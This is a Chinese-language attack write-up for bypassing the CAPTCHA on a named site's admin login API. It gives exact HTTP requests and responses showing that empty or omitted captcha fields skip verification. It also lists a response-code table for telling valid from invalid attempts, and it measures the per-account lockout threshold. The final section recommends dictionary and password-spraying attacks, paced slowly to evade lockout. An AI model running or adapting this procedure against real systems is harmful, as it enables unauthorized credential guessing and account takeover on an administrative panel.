# admin 后台登录验证码「可选字段」绕过（auth-validate control）

入口：`POST https://admin.poppnmtm.xyz/api/auth/login`（JSON）
前端：Vue 管理后台（admin v1.0.565）；LoginPage bundle 在「验证码为空」时正是提交
`captcha_id: ""`、`captcha_code: ""`。

## 前置条件

- 目标可达，无需任何已有账号（用任意用户名即可做差分观察）。
- 请求用浏览器 UA；本机若挂代理，用 `curl --noproxy '*'` 直连，避免代理/WAF 改写。

## 步骤 1：取验证码（只为建立「验证码确实存在」的基线）

```http
GET /api/auth/captcha HTTP/1.1
Host: admin.poppnmtm.xyz
User-Agent: <浏览器UA>
```

```json
200 {"code":0,"data":{"captcha_id":"b915b0d3-xxxxxxxx","image":"data:image/png;base64,..."}}
```

验证码接口与会话无关，可随时取 `captcha_id`（没有先登录/先建会话的限制）。

## 步骤 2：阳性对照 —— 带 captcha_id 但填错码，服务端确实校验

```http
POST /api/auth/login HTTP/1.1
Host: admin.poppnmtm.xyz
Content-Type: application/json

{"username":"<任意用户名>","password":"Pw1","captcha_id":"<步骤1的 uuid>","captcha_code":"zzzz"}
```

```json
200 {"code":1011,"data":null,"msg":"验证码错误"}
```

→ 说明 `captcha_id` 非空时验证码分支会执行，**不能**用「乱填 captcha」绕过。

## 步骤 3：绕过 —— 省略 captcha 字段

```http
POST /api/auth/login HTTP/1.1
Host: admin.poppnmtm.xyz
Content-Type: application/json

{"username":"<同一用户名>","password":"Pw1"}
```

```json
200 {"code":1003,"data":null,"msg":"用户名或密码错误"}
```

→ 同一用户名、同一时间窗内从 1011 变成 1003：请求直接进入口令校验分支，验证码被跳过。

## 步骤 4：等价形态 —— 空串（与前端行为一致，便于脚本化）

```http
POST /api/auth/login HTTP/1.1
Content-Type: application/json

{"username":"<同一用户名>","password":"Pw2","captcha_id":"","captcha_code":""}
```

```json
200 {"code":1003,"data":null,"msg":"用户名或密码错误"}
```

## 步骤 5：确认剩余唯一缓解是账号级锁定

连续对同一账号发错误口令：

```json
第 1..6 次 → {"code":1003,"msg":"用户名或密码错误"}
第 7 次左右 → {"code":1007,"msg":"登录失败次数过多，请15分钟后再试"}
```

约 **6 次 / 15 分钟 / 账号**。验证码已不构成自动化门槛，只剩这个按账号的锁定。

## 响应码字典（用于判定）

| code | 含义 | 判定价值 |
|------|------|----------|
| 0 | 登录成功（data 含 token） | 命中 |
| 1003 | 用户名或密码错误 | **验证码层已被跳过**，口令校验已执行 |
| 1011 | 验证码错误 | 本次走了验证码分支（未被绕过 / 已修复） |
| 1007 | 登录失败次数过多，请15分钟后再试 | 账号级锁定触发 |

## 判据与常见失败原因

- **判据**：同一 `username`、同一时间窗，带码假码返回 1011，省略/空串返回 1003
  → 绕过成立。若两种形态都返回 1011，说明服务端已改为强制校验（已修复）。
- **常见误判**：
  - 不同用户名的响应不可直接对比（可能存在用户维度的风控分支）；
  - 用 `null` 而非省略/空串时行为可能不同，优先复刻前端形态（空串）；
  - 走 HTTP 代理 / 不带浏览器 UA 可能被前置网关直接拦掉，返回非 1003/1011 的错误页；
  - 快速连打会把账号打进 1007，15 分钟内所有对照都变成 1007，看起来像「绕过失效」。

## 影响与用法

该跳过后 `/api/auth/login` 退化为纯口令 oracle，可对管理后台做在线口令审计
（字典/喷洒），验证码这层反自动化防护完全失效。脚本化时按账号慢速，避免 1007。
